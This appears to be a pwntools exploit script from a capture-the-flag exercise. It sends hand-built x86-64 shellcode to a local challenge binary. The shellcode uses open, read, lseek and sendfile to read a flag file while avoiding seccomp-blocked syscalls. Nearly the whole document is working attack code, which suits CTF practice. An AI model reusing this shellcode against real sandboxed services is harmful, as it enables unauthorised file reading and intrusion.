cd /home/kali/ctf/CodeRunner
python3 <<'PYEOF'
from pwn import *
context(arch='amd64', os='linux', log_level='debug')

# Null-byte-free ORW shellcode (seccomp kills execve + write -> use sendfile):
#   open("/flag",0,0) -> read(fd,rsp,0x80) -> lseek(fd,0,0) -> sendfile(1,fd,NULL,0x80)
#   with fallback to open("flag") if /flag is missing.
SC = (
    "4831c0"            # xor rax, rax
    "50"                # push rax            (null terminator)
    "48c7c0666c6167"    # mov rax, 0x67616c66 ("flag")
    "48c1e008"          # shl rax, 8
    "4883c02f"          # add rax, 0x2f       -> "/flag"
    "50"                # push rax
    "4889e7"            # mov rdi, rsp        ("/flag")
    "31f6"              # xor esi, esi        (O_RDONLY)
    "31d2"              # xor edx, edx        (mode)
    "4831c0"            # xor rax, rax
    "b002"              # mov al, 2           (SYS_open)
    "0f05"              # syscall
    "4889c7"            # mov rdi, rax        (fd)
    "4885c0"            # test rax, rax
    "7917"              # jns +0x17           (skip fallback if fd>=0)
    "4831c0"            # xor rax, rax
    "50"                # push rax
    "68666c6167"        # push 0x67616c66     ("flag")
    "4889e7"            # mov rdi, rsp
    "31f6"              # xor esi, esi
    "31d2"              # xor edx, edx
    "b002"              # mov al, 2
    "0f05"              # syscall
    "4889c7"            # mov rdi, rax
    "4889e6"            # mov rsi, rsp
    "4831c0"            # xor rax, rax
    "31d2"              # xor edx, edx
    "b280"              # mov dl, 0x80
    "0f05"              # syscall             (SYS_read)
    "31f6"              # xor esi, esi        (SEEK_SET)
    "31d2"              # xor edx, edx
    "b008"              # mov al, 8           (SYS_lseek)
    "0f05"              # syscall
    "4889fe"            # mov rsi, rdi        (in_fd)
    "6a01"              # push 1
    "5f"                # pop rdi             (out_fd = stdout)
    "31d2"              # xor edx, edx        (offset NULL)
    "4531d2"            # xor r10d, r10d
    "41b280"            # mov r10b, 0x80      (count)
    "b028"              # mov al, 40          (SYS_sendfile)
    "0f05"              # syscall
    "31ff"              # xor edi, edi
    "b03c"              # mov al, 60          (SYS_exit)
    "0f05"              # syscall
)

sc = bytes.fromhex(SC)
assert b"\x00" not in sc, "shellcode contains null byte"
assert len(sc) <= 0x80, f"shellcode too long: {len(sc)}"
log.info(f"shellcode length = {len(sc)}")

io = process('./CodeRunner')
io.recvuntil(b'Your code >')
io.send(sc)
data = io.recvall(timeout=3)
print("=== FLAG OUTPUT ===")
print(data.decode('latin-1', errors='replace'))
PYEOF
